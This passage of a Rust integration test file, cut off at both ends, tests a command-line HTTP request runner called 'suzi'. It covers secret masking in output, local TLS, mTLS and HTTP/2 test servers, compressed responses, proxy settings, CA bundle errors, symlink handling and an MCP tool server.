        assert!(!human.contains(secret), "human leaked sensitive data");
        assert!(!err.contains(secret), "stderr leaked sensitive data");
        assert!(!xml.contains(secret), "junit leaked sensitive data");
    }
    assert!(human.contains("(actual: ***)"), "{human}");
    assert!(human.contains("(actual: Bearer ***)"), "{human}");
    assert!(
        xml.contains("assertion failed: header x-api-key == mismatch (actual: ***)"),
        "{xml}"
    );
    assert!(xml.contains("actual: Bearer ***"), "{xml}");

    let out = suzi(dir.path(), &["run", "credscan.http", "--json"]);
    assert_eq!(out.status.code(), Some(1), "stderr: {}", stderr(&out));
    let rendered = stdout(&out);
    for secret in secrets {
        assert!(!rendered.contains(secret), "json leaked sensitive data");
    }
    let doc = json(&out);
    let scan = &doc["results"][0];
    let body = scan["response"]["body"].as_str().unwrap();
    assert!(body.contains("\"access_token\":\"***\""), "{body}");
    assert!(body.contains("\"github\":\"***\""), "{body}");
    assert!(body.contains("\"jwt\":\"***\""), "{body}");
    assert!(body.contains("\"bearer\":\"Bearer ***\""), "{body}");
    assert!(
        body.contains("\"form\":\"token=***&api_key=***\""),
        "{body}"
    );
    let headers = &scan["response"]["headers"];
    assert_eq!(headers["authorization"], "Bearer ***");
    assert_eq!(headers["proxy-authorization"], "Basic ***");
    assert_eq!(headers["set-cookie"], "sid=***; Path=/; HttpOnly");
    assert_eq!(headers["x-api-key"], "***");
    assert_eq!(headers["x-auth-token"], "***");
    assert_eq!(scan["assertions"][0]["passed"], true);
    assert_eq!(scan["assertions"][0]["actual"], "200");
    assert_eq!(scan["assertions"][1]["passed"], true);
    assert_eq!(scan["assertions"][1]["actual"], "***");
    assert_eq!(scan["assertions"][2]["passed"], false);
    assert_eq!(scan["assertions"][2]["actual"], "***");

    let form = &doc["results"][1];
    assert_eq!(form["response"]["body"], "token=***&password=***");
    assert_eq!(form["response"]["headers"]["x-echo-form"], "***");
    assert_eq!(form["assertions"][1]["actual"], "***");

    let replay = &doc["results"][2];
    assert_eq!(replay["assertions"][1]["passed"], true);
    assert_eq!(replay["assertions"][1]["actual"], "Bearer ***");
    let replay_url = replay["url"].as_str().unwrap();
    assert!(replay_url.contains("token=***"), "{replay_url}");
    assert!(replay_url.contains("form=***"), "{replay_url}");
    let replay_body = replay["response"]["body"].as_str().unwrap();
    assert!(
        replay_body.contains("\"auth\":\"Bearer ***\""),
        "{replay_body}"
    );

    let recorded = server.requests();
    assert_eq!(recorded.len(), 6);
    let last = recorded.last().unwrap();
    assert!(
        last.target.contains("token=json-access-token-9a1b"),
        "{}",
        last.target
    );
    assert!(
        last.target.contains("form=form-body-token-9a1b"),
        "{}",
        last.target
    );
    assert_eq!(
        last.headers.get("authorization").map(String::as_str),
        Some("Bearer json-access-token-9a1b")
    );
    assert_eq!(
        last.headers.get("x-custom").map(String::as_str),
        Some("form-body-token-9a1b")
    );
}

#[test]
fn response_scan_hides_contextual_short_and_numeric_values_only_in_their_fields() {
    let dir = TestDir::new("credscansafe");
    let server = TestServer::start();
    dir.write(
        "safe.http",
        &format!(
            "# @name safe\n# @assert status == 200\nGET {}/credscan-safe\n",
            server.base()
        ),
    );
    let out = suzi(dir.path(), &["run", "safe.http", "--json"]);
    assert_eq!(out.status.code(), Some(0), "stderr: {}", stderr(&out));
    let doc = json(&out);
    assert_eq!(
        doc["results"][0]["response"]["body"],
        r#"{"note":"ordinary words","token":"***","password":"***","cred":"raw-unknown-secret-999"}"#
    );
}

#[test]
fn version_reports_package_version() {
    let dir = TestDir::new("version");
    let out = suzi(dir.path(), &["--version"]);
    assert_eq!(out.status.code(), Some(0), "stderr: {}", stderr(&out));
    assert_eq!(
        stdout(&out),
        format!("suzi {}\n", env!("CARGO_PKG_VERSION"))
    );
    assert!(stderr(&out).is_empty(), "stderr: {}", stderr(&out));
}

#[test]
fn clap_usage_errors_exit_2() {
    let dir = TestDir::new("clap");
    let out = suzi(dir.path(), &["run", "--timeout", "0"]);
    assert_eq!(out.status.code(), Some(2));
    assert!(!stderr(&out).is_empty());
    let out = suzi(dir.path(), &["bogus"]);
    assert_eq!(out.status.code(), Some(2));
    let out = suzi(dir.path(), &["secret", "set"]);
    assert_eq!(out.status.code(), Some(2));
    let out = suzi(dir.path(), &["ui", "--port", "nope"]);
    assert_eq!(out.status.code(), Some(2));
    let out = suzi(dir.path(), &["ui", "--port", "70000"]);
    assert_eq!(out.status.code(), Some(2));
    let out = suzi(dir.path(), &["--help"]);
    assert_eq!(out.status.code(), Some(0));
    assert!(stdout(&out).contains("Usage:"));
}

struct TlsServer {
    addr: SocketAddr,
    ca_pem: String,
    client_identity: Option<(String, String)>,
    connections: Arc<AtomicUsize>,
    stop: Arc<AtomicBool>,
    handle: Option<JoinHandle<()>>,
}

fn test_distinguished_name(common_name: &str) -> DistinguishedName {
    let mut name = DistinguishedName::new();
    name.push(DnType::CommonName, common_name);
    name
}

fn generate_tls_config(alpn: Vec<Vec<u8>>) -> (String, Arc<ServerConfig>) {
    let ca_key = KeyPair::generate().unwrap();
    let mut ca_params = CertificateParams::new(Vec::<String>::new()).unwrap();
    ca_params.distinguished_name = test_distinguished_name("suzi test CA");
    ca_params.is_ca = IsCa::Ca(BasicConstraints::Unconstrained);
    ca_params.key_usages = vec![KeyUsagePurpose::KeyCertSign, KeyUsagePurpose::CrlSign];
    let ca_cert = ca_params.self_signed(&ca_key).unwrap();
    let server_key = KeyPair::generate().unwrap();
    let mut server_params = CertificateParams::new(vec!["127.0.0.1".to_string()]).unwrap();
    server_params.distinguished_name = test_distinguished_name("suzi test server");
    server_params.key_usages = vec![KeyUsagePurpose::DigitalSignature];
    server_params.extended_key_usages = vec![ExtendedKeyUsagePurpose::ServerAuth];
    server_params.use_authority_key_identifier_extension = true;
    let server_cert = server_params
        .signed_by(&server_key, &Issuer::from_params(&ca_params, &ca_key))
        .unwrap();
    let provider = Arc::new(rustls::crypto::aws_lc_rs::default_provider());
    let mut config = ServerConfig::builder_with_provider(provider)
        .with_safe_default_protocol_versions()
        .unwrap()
        .with_no_client_auth()
        .with_single_cert(
            vec![server_cert.der().clone()],
            PrivateKeyDer::Pkcs8(PrivatePkcs8KeyDer::from(server_key.serialize_der())),
        )
        .unwrap();
    config.alpn_protocols = alpn;
    (ca_cert.pem(), Arc::new(config))
}

fn generate_mtls_config(alpn: Vec<Vec<u8>>) -> (String, String, String, Arc<ServerConfig>) {
    let ca_key = KeyPair::generate().unwrap();
    let mut ca_params = CertificateParams::new(Vec::<String>::new()).unwrap();
    ca_params.distinguished_name = test_distinguished_name("suzi test CA");
    ca_params.is_ca = IsCa::Ca(BasicConstraints::Unconstrained);
    ca_params.key_usages = vec![KeyUsagePurpose::KeyCertSign, KeyUsagePurpose::CrlSign];
    let ca_cert = ca_params.self_signed(&ca_key).unwrap();
    let server_key = KeyPair::generate().unwrap();
    let mut server_params = CertificateParams::new(vec!["127.0.0.1".to_string()]).unwrap();
    server_params.distinguished_name = test_distinguished_name("suzi test server");
    server_params.key_usages = vec![KeyUsagePurpose::DigitalSignature];
    server_params.extended_key_usages = vec![ExtendedKeyUsagePurpose::ServerAuth];
    server_params.use_authority_key_identifier_extension = true;
    let server_cert = server_params
        .signed_by(&server_key, &Issuer::from_params(&ca_params, &ca_key))
        .unwrap();
    let client_key = KeyPair::generate().unwrap();
    let mut client_params = CertificateParams::new(Vec::<String>::new()).unwrap();
    client_params.distinguished_name = test_distinguished_name("suzi test client");
    client_params.key_usages = vec![KeyUsagePurpose::DigitalSignature];
    client_params.extended_key_usages = vec![ExtendedKeyUsagePurpose::ClientAuth];
    client_params.use_authority_key_identifier_extension = true;
    let client_cert = client_params
        .signed_by(&client_key, &Issuer::from_params(&ca_params, &ca_key))
        .unwrap();
    let provider = Arc::new(rustls::crypto::aws_lc_rs::default_provider());
    let mut roots = rustls::RootCertStore::empty();
    roots.add(ca_cert.der().clone()).unwrap();
    let verifier = rustls::server::WebPkiClientVerifier::builder_with_provider(
        Arc::new(roots),
        Arc::clone(&provider),
    )
    .build()
    .unwrap();
    let mut config = ServerConfig::builder_with_provider(provider)
        .with_safe_default_protocol_versions()
        .unwrap()
        .with_client_cert_verifier(verifier)
        .with_single_cert(
            vec![server_cert.der().clone()],
            PrivateKeyDer::Pkcs8(PrivatePkcs8KeyDer::from(server_key.serialize_der())),
        )
        .unwrap();
    config.alpn_protocols = alpn;
    (
        ca_cert.pem(),
        client_cert.pem(),
        client_key.serialize_pem(),
        Arc::new(config),
    )
}

impl TlsServer {
    fn start() -> Self {
        let (ca_pem, config) = generate_tls_config(Vec::new());
        Self::start_with(ca_pem, config, None)
    }

    fn start_mtls() -> Self {
        let (ca_pem, client_cert_pem, client_key_pem, config) = generate_mtls_config(Vec::new());
        Self::start_with(ca_pem, config, Some((client_cert_pem, client_key_pem)))
    }

    fn start_with(
        ca_pem: String,
        config: Arc<ServerConfig>,
        client_identity: Option<(String, String)>,
    ) -> Self {
        let listener = TcpListener::bind("127.0.0.1:0").unwrap();
        listener.set_nonblocking(true).unwrap();
        let addr = listener.local_addr().unwrap();
        let connections = Arc::new(AtomicUsize::new(0));
        let stop = Arc::new(AtomicBool::new(false));

        let connections_thread = Arc::clone(&connections);
        let stop_thread = Arc::clone(&stop);
        let handle = thread::spawn(move || {
            while !stop_thread.load(Ordering::SeqCst) {
                match listener.accept() {
                    Ok((stream, _)) => {
                        connections_thread.fetch_add(1, Ordering::SeqCst);
                        let _ = stream.set_nonblocking(false);
                        let _ = stream.set_read_timeout(Some(Duration::from_secs(5)));
                        let _ = stream.set_write_timeout(Some(Duration::from_secs(5)));
                        let Ok(conn) = ServerConnection::new(Arc::clone(&config)) else {
                            continue;
                        };
                        let mut tls = rustls::StreamOwned::new(conn, stream);
                        let Some(req) = read_request(&mut tls) else {
                            continue;
                        };
                        let response = route(&req);
                        write_response(&mut tls, response);
                        tls.conn.send_close_notify();
                        let _ = tls.flush();
                    }
                    Err(e) if e.kind() == std::io::ErrorKind::WouldBlock => {
                        thread::sleep(Duration::from_millis(2));
                    }
                    Err(_) => break,
                }
            }
        });

        Self {
            addr,
            ca_pem,
            client_identity,
            connections,
            stop,
            handle: Some(handle),
        }
    }

    fn client_cert_pem(&self) -> &str {
        &self.client_identity.as_ref().unwrap().0
    }

    fn client_key_pem(&self) -> &str {
        &self.client_identity.as_ref().unwrap().1
    }

    fn request_count(&self) -> usize {
        self.connections.load(Ordering::SeqCst)
    }
}

impl Drop for TlsServer {
    fn drop(&mut self) {
        self.stop.store(true, Ordering::SeqCst);
        let _ = TcpStream::connect(self.addr);
        if let Some(handle) = self.handle.take() {
            let _ = handle.join();
        }
    }
}

struct H2Server {
    addr: SocketAddr,
    ca_pem: String,
    stop: Arc<AtomicBool>,
    handle: Option<JoinHandle<()>>,
}

impl H2Server {
    fn start() -> Self {
        let (ca_pem, config) = generate_tls_config(vec![b"h2".to_vec()]);
        let listener = TcpListener::bind("127.0.0.1:0").unwrap();
        listener.set_nonblocking(true).unwrap();
        let addr = listener.local_addr().unwrap();
        let stop = Arc::new(AtomicBool::new(false));
        let stop_thread = Arc::clone(&stop);

        let handle = thread::spawn(move || {
            let rt = tokio::runtime::Builder::new_current_thread()
                .enable_io()
                .build()
                .unwrap();
            rt.block_on(async move {
                let listener = tokio::net::TcpListener::from_std(listener).unwrap();
                loop {
                    if stop_thread.load(Ordering::SeqCst) {
                        break;
                    }
                    let Ok((stream, _)) = listener.accept().await else {
                        break;
                    };
                    if stop_thread.load(Ordering::SeqCst) {
                        break;
                    }
                    let acceptor = tokio_rustls::TlsAcceptor::from(Arc::clone(&config));
                    let Ok(tls) = acceptor.accept(stream).await else {
                        continue;
                    };
                    if tls.get_ref().1.alpn_protocol() != Some(b"h2") {
                        continue;
                    }
                    let Ok(mut conn) = h2::server::handshake(tls).await else {
                        continue;
                    };
                    while let Some(Ok((_req, mut respond))) = conn.accept().await {
                        let body = br#"{"data":[{"id":"u1"}],"protocol":"h2"}"#;
                        let response = http::Response::builder()
                            .status(200)
                            .header("content-type", "application/json")
                            .body(())
                            .unwrap();
                        if let Ok(mut send) = respond.send_response(response, false) {
                            let _ = send.send_data(bytes::Bytes::from_static(body), true);
                        }
                    }
                }
            });
        });

        Self {
            addr,
            ca_pem,
            stop,
            handle: Some(handle),
        }
    }
}

impl Drop for H2Server {
    fn drop(&mut self) {
        self.stop.store(true, Ordering::SeqCst);
        let _ = TcpStream::connect(self.addr);
        if let Some(handle) = self.handle.take() {
            let _ = handle.join();
        }
    }
}

#[test]
fn http2_is_negotiated_over_tls() {
    let dir = TestDir::new("http2");
    let server = H2Server::start();
    dir.write(
        "h2.http",
        &format!(
            "\
# @name h2
# @assert status == 200
# @assert jsonpath $.protocol == h2
# @assert jsonpath $.data[0].id == u1
GET https://{}/h2
",
            server.addr
        ),
    );
    dir.write("ca.pem", &server.ca_pem);

    let out = suzi(
        dir.path(),
        &["run", "h2.http", "--cacert", "ca.pem", "--json"],
    );
    assert_eq!(out.status.code(), Some(0), "stderr: {}", stderr(&out));
    let doc = json(&out);
    assert_eq!(doc["results"][0]["status"], 200);
    assert!(doc["results"][0].get("error").is_none_or(Value::is_null));
    assert_eq!(
        doc["results"][0]["response"]["body"],
        r#"{"data":[{"id":"u1"}],"protocol":"h2"}"#
    );
}

#[test]
fn compressed_responses_are_decoded() {
    let dir = TestDir::new("compressed");
    let server = TestServer::start();
    dir.write(
        "compressed.http",
        &format!(
            "\
# @name gzip
# @assert status == 200
# @assert jsonpath $.compressed == ok
# @assert jsonpath $.data[0].id == u1
GET {}/gzip
###
# @name deflate
# @assert status == 200
# @assert jsonpath $.compressed == ok
GET {}/deflate
###
# @name brotli
# @assert status == 200
# @assert jsonpath $.compressed == ok
GET {}/brotli
",
            server.base(),
            server.base(),
            server.base()
        ),
    );
    let out = suzi(dir.path(), &["run", "compressed.http", "--json"]);
    assert_eq!(out.status.code(), Some(0), "stderr: {}", stderr(&out));
    let doc = json(&out);
    assert_eq!(
        doc["summary"],
        serde_json::json!({"total": 3, "passed": 3, "failed": 0})
    );
    for result in doc["results"].as_array().unwrap() {
        assert_eq!(
            result["response"]["body"],
            r#"{"compressed":"ok","data":[{"id":"u1"}]}"#
        );
    }
}

#[test]
fn http_proxy_and_no_proxy_are_honored() {
    let dir = TestDir::new("proxy");
    let target = TestServer::start();
    let proxy = TestServer::start();
    let target_base = target.base();
    let proxy_base = proxy.base();
    dir.write(
        "proxy.http",
        &format!("# @assert status == 200\nGET {target_base}/proxy-target\n"),
    );

    let out = suzi_with_env(
        dir.path(),
        &["run", "proxy.http", "--json"],
        &[("HTTP_PROXY", &proxy_base)],
    );
    assert_eq!(out.status.code(), Some(0), "stderr: {}", stderr(&out));
    assert_eq!(target.request_count(), 0);
    assert_eq!(proxy.request_count(), 1);
    let proxied = proxy.requests();
    assert!(
        proxied[0].target.starts_with("http://") && proxied[0].target.ends_with("/proxy-target"),
        "unexpected proxy request target: {}",
        proxied[0].target
    );

    let out = suzi_with_env(
        dir.path(),
        &["run", "proxy.http", "--json"],
        &[("HTTP_PROXY", &proxy_base), ("NO_PROXY", "127.0.0.1")],
    );
    assert_eq!(out.status.code(), Some(0), "stderr: {}", stderr(&out));
    assert_eq!(target.request_count(), 1);
    assert_eq!(proxy.request_count(), 1);
}

#[test]
fn https_proxy_sends_connect_to_proxy() {
    let dir = TestDir::new("httpsproxy");
    let target = TestServer::start();
    let proxy = TestServer::start();
    let proxy_base = proxy.base();
    dir.write(
        "https.http",
        &format!("GET https://{}/secure\n", target.addr),
    );

    let out = suzi_with_env(
        dir.path(),
        &["run", "https.http", "--json"],
        &[("HTTPS_PROXY", &proxy_base)],
    );
    assert_eq!(out.status.code(), Some(1), "stderr: {}", stderr(&out));
    assert_eq!(target.request_count(), 0);
    assert_eq!(proxy.request_count(), 1);
    let proxied = proxy.requests();
    assert_eq!(proxied[0].method, "CONNECT");
    assert_eq!(proxied[0].target, target.addr.to_string());
}

#[test]
fn https_proxy_takes_precedence_over_all_proxy() {
    let dir = TestDir::new("httpsproxy-precedence");
    let target = TestServer::start();
    let proxy_all = TestServer::start();
    let proxy_https = TestServer::start();
    let all_base = proxy_all.base();
    let https_base = proxy_https.base();
    dir.write(
        "https.http",
        &format!("GET https://{}/secure\n", target.addr),
    );
    let out = suzi_with_env(
        dir.path(),
        &["run", "https.http", "--json"],
        &[("ALL_PROXY", &all_base), ("HTTPS_PROXY", &https_base)],
    );
    assert_eq!(out.status.code(), Some(1), "stderr: {}", stderr(&out));
    assert_eq!(target.request_count(), 0);
    assert_eq!(proxy_all.request_count(), 0);
    assert_eq!(proxy_https.request_count(), 1);
    let proxied = proxy_https.requests();
    assert_eq!(proxied[0].method, "CONNECT");
    assert_eq!(proxied[0].target, target.addr.to_string());
}

#[test]
fn custom_cacert_trust_works_and_bad_cacert_exits_2() {
    let dir = TestDir::new("cacert");
    let tls = TlsServer::start();
    dir.write(
        "https.http",
        &format!(
            "\
# @name secure
# @assert status == 200
# @assert jsonpath $.data[0].id == u1
GET https://{}/secure
",
            tls.addr
        ),
    );
    dir.write("ca.pem", &tls.ca_pem);
    dir.write("bad.pem", "not a certificate\n");
    dir.write("empty.pem", "");

    let out = suzi(dir.path(), &["run", "https.http"]);
    assert_eq!(out.status.code(), Some(1), "stderr: {}", stderr(&out));

    let out = suzi(
        dir.path(),
        &["run", "https.http", "--cacert", "ca.pem", "--json"],
    );
    assert_eq!(out.status.code(), Some(0), "stderr: {}", stderr(&out));
    let doc = json(&out);
    assert_eq!(doc["results"][0]["status"], 200);
    assert_eq!(
        doc["results"][0]["response"]["body"],
        r#"{"data":[{"id":"u1"}]}"#
    );
    let connections_after_success = tls.request_count();

    let cases: [(&str, &[&str], &str); 4] = [
        (
            "missing.pem",
            &["run", "https.http", "--cacert", "missing.pem"],
            "failed to read CA certificate bundle",
        ),
        (
            "bad.pem",
            &["run", "https.http", "--cacert", "bad.pem"],
            "invalid CA certificate bundle",
        ),
        (
            "empty.pem",
            &["run", "https.http", "--cacert", "empty.pem"],
            "invalid CA certificate bundle",
        ),
        (
            "missing.pem",
            &["run", "https.http", "--dry-run", "--cacert", "missing.pem"],
            "failed to read CA certificate bundle",
        ),
    ];
    for (path, args, expected) in cases {
        let out = suzi(dir.path(), args);
        assert_eq!(
            out.status.code(),
            Some(2),
            "case {path} {args:?}: stdout: {}, stderr: {}",
            stdout(&out),
            stderr(&out)
        );
        assert!(
            stderr(&out).contains(expected),
            "case {path}: {}",
            stderr(&out)
        );
        assert!(stdout(&out).is_empty(), "case {path}: {}", stdout(&out));
        assert_eq!(
            tls.request_count(),
            connections_after_success,
            "case {path}"
        );
    }
}

#[cfg(unix)]
struct ReadOnlyDirGuard {
    path: PathBuf,
}

#[cfg(unix)]
impl ReadOnlyDirGuard {
    fn new(path: &Path) -> Self {
        fs::set_permissions(path, fs::Permissions::from_mode(0o555)).unwrap();
        Self {
            path: path.to_path_buf(),
        }
    }
}

#[cfg(unix)]
impl Drop for ReadOnlyDirGuard {
    fn drop(&mut self) {
        let _ = fs::set_permissions(&self.path, fs::Permissions::from_mode(0o755));
    }
}

#[test]
#[cfg(unix)]
fn directory_symlink_loop_runs_request_once() {
    let dir = TestDir::new("symlinkloop");
    let server = TestServer::start();
    dir.write(
        "a.http",
        &format!("# @name ping\nGET {}/ping\n", server.base()),
    );
    let sub = dir.path().join("sub");
    fs::create_dir_all(&sub).unwrap();
    symlink(dir.path(), sub.join("loop")).unwrap();

    let out = suzi(dir.path(), &["run", ".", "--json"]);
    assert_eq!(out.status.code(), Some(0), "stderr: {}", stderr(&out));
    let value = json(&out);
    assert_eq!(
        value["summary"],
        serde_json::json!({"total": 1, "passed": 1, "failed": 0})
    );
    assert_eq!(server.request_count(), 1);
}

#[test]
#[cfg(unix)]
fn directory_symlinked_file_alias_runs_once() {
    let dir = TestDir::new("symlinkfile");
    let server = TestServer::start();
    dir.write(
        "a.http",
        &format!("# @name ping\nGET {}/ping\n", server.base()),
    );
    symlink(dir.path().join("a.http"), dir.path().join("link.http")).unwrap();

    let out = suzi(dir.path(), &["run", ".", "--json"]);
    assert_eq!(out.status.code(), Some(0), "stderr: {}", stderr(&out));
    let value = json(&out);
    assert_eq!(value["results"].as_array().unwrap().len(), 1);
    assert_eq!(
        value["summary"],
        serde_json::json!({"total": 1, "passed": 1, "failed": 0})
    );
    assert_eq!(server.request_count(), 1);
    assert_eq!(server.requests().len(), 1);
}

#[test]
#[cfg(unix)]
fn read_only_cwd_dry_run_and_environment_secret_resolution() {
    let dir = TestDir::new("readonly");
    dir.write(
        "a.http",
        "GET https://example.test/ping?t={{secret:ro_tok}}&u={{ro_user}}\n",
    );
    let guard = ReadOnlyDirGuard::new(dir.path());

    let out = suzi_with_env(
        dir.path(),
        &["run", "a.http", "--dry-run"],
        &[
            ("SUZI_SECRET_RO_TOK", "ro-secret-abc"),
            ("ro_user", "alice"),
        ],
    );
    assert_eq!(out.status.code(), Some(0), "stderr: {}", stderr(&out));
    let text = stdout(&out);
    assert!(text.contains("t=***"), "{text}");
    assert!(text.contains("u=alice"), "{text}");
    assert!(!text.contains("ro-secret-abc"), "{text}");
    assert!(!dir.path().join(".suzi").exists());
    drop(guard);
}

fn run_mcp_session(
    dir: &TestDir,
    envs: &[(&str, &str)],
    input: &str,
) -> (std::process::ExitStatus, String, String) {
    let mut cmd = suzi_bin();
    cmd.current_dir(dir.path())
        .args(["mcp"])
        .env_remove("SUZI_SECRET_TOK")
        .stdin(Stdio::piped())
        .stdout(Stdio::piped())
        .stderr(Stdio::piped());
    for (key, value) in envs {
        cmd.env(key, value);
    }
    let mut child = cmd.spawn().unwrap();
    let mut stdin = child.stdin.take().unwrap();
    stdin.write_all(input.as_bytes()).unwrap();
    drop(stdin);

    let mut child_stdout = child.stdout.take().unwrap();
    let mut child_stderr = child.stderr.take().unwrap();
    let (out_tx, out_rx) = mpsc::channel();
    let (err_tx, err_rx) = mpsc::channel();
    thread::spawn(move || {
        let mut buf = Vec::new();
        let _ = child_stdout.read_to_end(&mut buf);
        let _ = out_tx.send(buf);
    });
    thread::spawn(move || {
        let mut buf = Vec::new();
        let _ = child_stderr.read_to_end(&mut buf);
        let _ = err_tx.send(buf);
    });

    let deadline = Instant::now() + Duration::from_secs(10);
    let status = loop {
        if let Some(status) = child.try_wait().unwrap() {
            break status;
        }
        if Instant::now() >= deadline {
            let _ = child.kill();
            let _ = child.wait();
            panic!("suzi mcp did not exit after stdin closed");
        }
        thread::sleep(Duration::from_millis(10));
    };
    let stdout_bytes = out_rx
        .recv_timeout(Duration::from_secs(5))
        .expect("timed out reading suzi mcp stdout");
    let stderr_bytes = err_rx
        .recv_timeout(Duration::from_secs(5))
        .expect("timed out reading suzi mcp stderr");
    (
        status,
        String::from_utf8_lossy(&stdout_bytes).to_string(),
        String::from_utf8_lossy(&stderr_bytes).to_string(),
    )
}

fn parse_mcp_responses(stdout_text: &str, stderr_text: &str) -> BTreeMap<i64, Value> {
    let mut responses = BTreeMap::new();
    for line in stdout_text.lines() {
        let msg: Value = serde_json::from_str(line).unwrap_or_else(|e| {
            panic!("stdout line is not JSON ({e}): {line:?}\nstderr: {stderr_text}")
        });
        assert_eq!(msg["jsonrpc"], "2.0", "not a JSON-RPC message: {line}");
        let id = msg["id"]
            .as_i64()
            .unwrap_or_else(|| panic!("missing id: {line}"));
        assert!(
            msg.get("result").is_some() || msg.get("error").is_some(),
            "{line}"
        );
        assert!(responses.insert(id, msg).is_none(), "duplicate id {id}");
    }
    assert!(
        !stderr_text.contains("\"jsonrpc\""),
        "protocol leaked to stderr: {stderr_text}"
    );
    responses
}

fn content_text(call: &Value) -> Value {
    let text = call["content"][0]["text"]
        .as_str()
        .unwrap_or_else(|| panic!("MCP result missing text content: {call}"));
    serde_json::from_str(text)
        .unwrap_or_else(|e| panic!("MCP text content is not JSON ({e}): {call}"))
}

fn assert_tool_annotations(tools: &[Value]) {
    let annotations = |name: &str| {
        tools
            .iter()
            .find(|t| t["name"] == name)
            .unwrap_or_else(|| panic!("missing tool {name}"))["annotations"]
            .clone()
    };
    assert_eq!(
        annotations("list_requests"),
        serde_json::json!({
            "readOnlyHint": true,
            "destructiveHint": false,
            "idempotentHint": true,
            "openWorldHint": false
        })
    );
    assert_eq!(
        annotations("describe_requests"),
        serde_json::json!({
            "readOnlyHint": true,
            "destructiveHint": false,
            "idempotentHint": true,
            "openWorldHint": false
        })
    );
    assert_eq!(
        annotations("list_environments"),
        serde_json::json!({
            "readOnlyHint": true,
            "destructiveHint": false,
            "idempotentHint": true,
            "openWorldHint": false
        })
    );
    assert_eq!(
        annotations("list_secrets"),
        serde_json::json!({
            "readOnlyHint": true,
            "destructiveHint": false,
            "idempotentHint": true,
            "openWorldHint": false
        })
    );
    assert_eq!(
        annotations("list_sessions"),
        serde_json::json!({
            "readOnlyHint": true,
            "destructiveHint": false,
            "idempotentHint": true,
            "openWorldHint": false
        })
    );
    assert_eq!(annotations("get_schema"), annotations("list_requests"));
    assert_eq!(annotations("validate"), annotations("list_requests"));
    assert_eq!(
        annotations("run_requests"),
        serde_json::json!({
            "readOnlyHint": false,
            "destructiveHint": true,
            "idempotentHint": false,
            "openWorldHint": true
        })
    );
}

#[test]
fn mcp_stdio_protocol_and_tools() {
    let dir = TestDir::new("mcpstdio");
    let request_file = dir.write(
        "a.http",
        "@base = https://file.example\n# @name ping\nGET {{base}}/ping?t={{secret:tok}}&q={{plain}}\n",
    );
    dir.write(
        "run.http",
        "# @name dry\n# @assert status == 200\nGET https://file.example/run?t={{secret:tok}}\n",
    );
    let list_pattern = format!("{}/a.http", dir.path().display());
    let run_pattern = format!("{}/run.http", dir.path().display());
    let input = format!(
        "{}\n{}\n{}\n{}\n{}\n{}\n",
        serde_json::json!({
            "jsonrpc": "2.0",
            "id": 1,
            "method": "initialize",
            "params": {
                "protocolVersion": "2025-06-18",
                "capabilities": {},
                "clientInfo": {"name": "integration-test", "version": "0.1.0"}
            }
        }),
        serde_json::json!({"jsonrpc": "2.0", "method": "notifications/initialized"}),
        serde_json::json!({"jsonrpc": "2.0", "id": 2, "method": "tools/list"}),
        serde_json::json!({
            "jsonrpc": "2.0",
            "id": 3,
            "method": "tools/call",
            "params": {"name": "list_requests", "arguments": {"pattern": list_pattern}}
        }),
        serde_json::json!({
            "jsonrpc": "2.0",
            "id": 4,
            "method": "tools/call",
            "params": {"name": "run_requests", "arguments": {"pattern": run_pattern, "dry_run": true}}
        }),
        serde_json::json!({
            "jsonrpc": "2.0",
            "id": 5,
            "method": "tools/call",
            "params": {"name": "list_requests", "arguments": {"pattern": "["}}
        }),
    );

    let (status, stdout_text, stderr_text) = run_mcp_session(
        &dir,
        &[("SUZI_SECRET_TOK", "legacy-mcp-secret-123")],
        &input,
    );
    assert_eq!(status.code(), Some(0), "stderr: {stderr_text}");
    let responses = parse_mcp_responses(&stdout_text, &stderr_text);

    assert!(responses[&1]["error"].is_null(), "{:?}", responses[&1]);
    assert!(responses[&1]["result"]["capabilities"]["tools"].is_object());
    assert_eq!(responses[&1]["result"]["protocolVersion"], "2025-06-18");

    let tools = responses[&2]["result"]["tools"].as_array().unwrap();
    let names: Vec<&str> = tools.iter().map(|t| t["name"].as_str().unwrap()).collect();
    assert_eq!(
        names,
        [
            "describe_requests",
            "get_schema",
            "list_environments",
            "list_requests",
            "list_secrets",
            "list_sessions",
            "run_requests",
            "validate"
        ]
    );
    assert_tool_annotations(tools);

    let call = &responses[&3]["result"];
    assert_eq!(call["isError"], false);
    assert_eq!(call["content"][0]["type"], "text");
    // Legacy peers get a text fallback for non-object structured content.
    assert!(
        call.get("structuredContent").is_none(),
        "legacy list_requests should not carry array structuredContent: {call}"
    );
    let listed: Value = serde_json::from_str(call["content"][0]["text"].as_str().unwrap()).unwrap();
    assert_eq!(
        listed,
        serde_json::json!([{
            "file": request_file.display().to_string().replace('\\', "/"),
            "name": "ping",
            "method": "GET",
            "url": "{{base}}/ping?t=***&q={{plain}}",
            "tags": []
        }])
    );

    let run_call = &responses[&4]["result"];
    assert_eq!(run_call["isError"], false);
    let run_text: Value =
        serde_json::from_str(run_call["content"][0]["text"].as_str().unwrap()).unwrap();
    assert_eq!(run_call["structuredContent"], run_text);
    assert_eq!(
        run_text["summary"],
        serde_json::json!({"total": 1, "passed": 1, "failed": 0})
    );
    assert_eq!(
        run_text["results"][0]["url"],
        "https://file.example/run?t=***"
    );

    let error_call = &responses[&5]["result"];
    assert_eq!(error_call["isError"], true);
    let error_envelope = &error_call["structuredContent"]["error"];
    assert_eq!(error_envelope["code"], "usage", "{error_call}");
    assert_eq!(error_envelope["context"]["tool"], "list_requests");
    assert_eq!(error_envelope["context"]["argument"], "pattern");
    assert_eq!(
        content_text(error_call),
        error_call["structuredContent"],
        "{error_call}"
    );
    let error_text = error_call["content"][0]["text"].as_str().unwrap();
    assert!(
        error_text.contains("invalid glob pattern `***`"),
        "{error_text}"
    );
    assert!(!error_text.contains("`[`"), "{error_text}");
    assert!(!stdout_text.contains("legacy-mcp-secret-123"));
    assert!(!stderr_text.contains("legacy-mcp-secret-123"));
}

#[test]
fn mcp_stdio_inline_2026_07_28_returns_structured_content() {
    let dir = TestDir::new("mcpinline");
    let request_file = dir.write(
        "a.http",
        "@base = https://file.example\n# @name ping\nGET {{base}}/ping?t={{secret:tok}}\n",
    );
    let pattern = format!("{}/a.http", dir.path().display());
    let meta = serde_json::json!({
        "io.modelcontextprotocol/protocolVersion": "2026-07-28",
        "io.modelcontextprotocol/clientCapabilities": {}
    });
    let input = format!(
        "{}\n{}\n",
        serde_json::json!({
            "jsonrpc": "2.0",
            "id": 1,
            "method": "tools/call",
            "params": {
                "_meta": meta,
                "name": "list_requests",
                "arguments": {"pattern": pattern}
            }
        }),
        serde_json::json!({
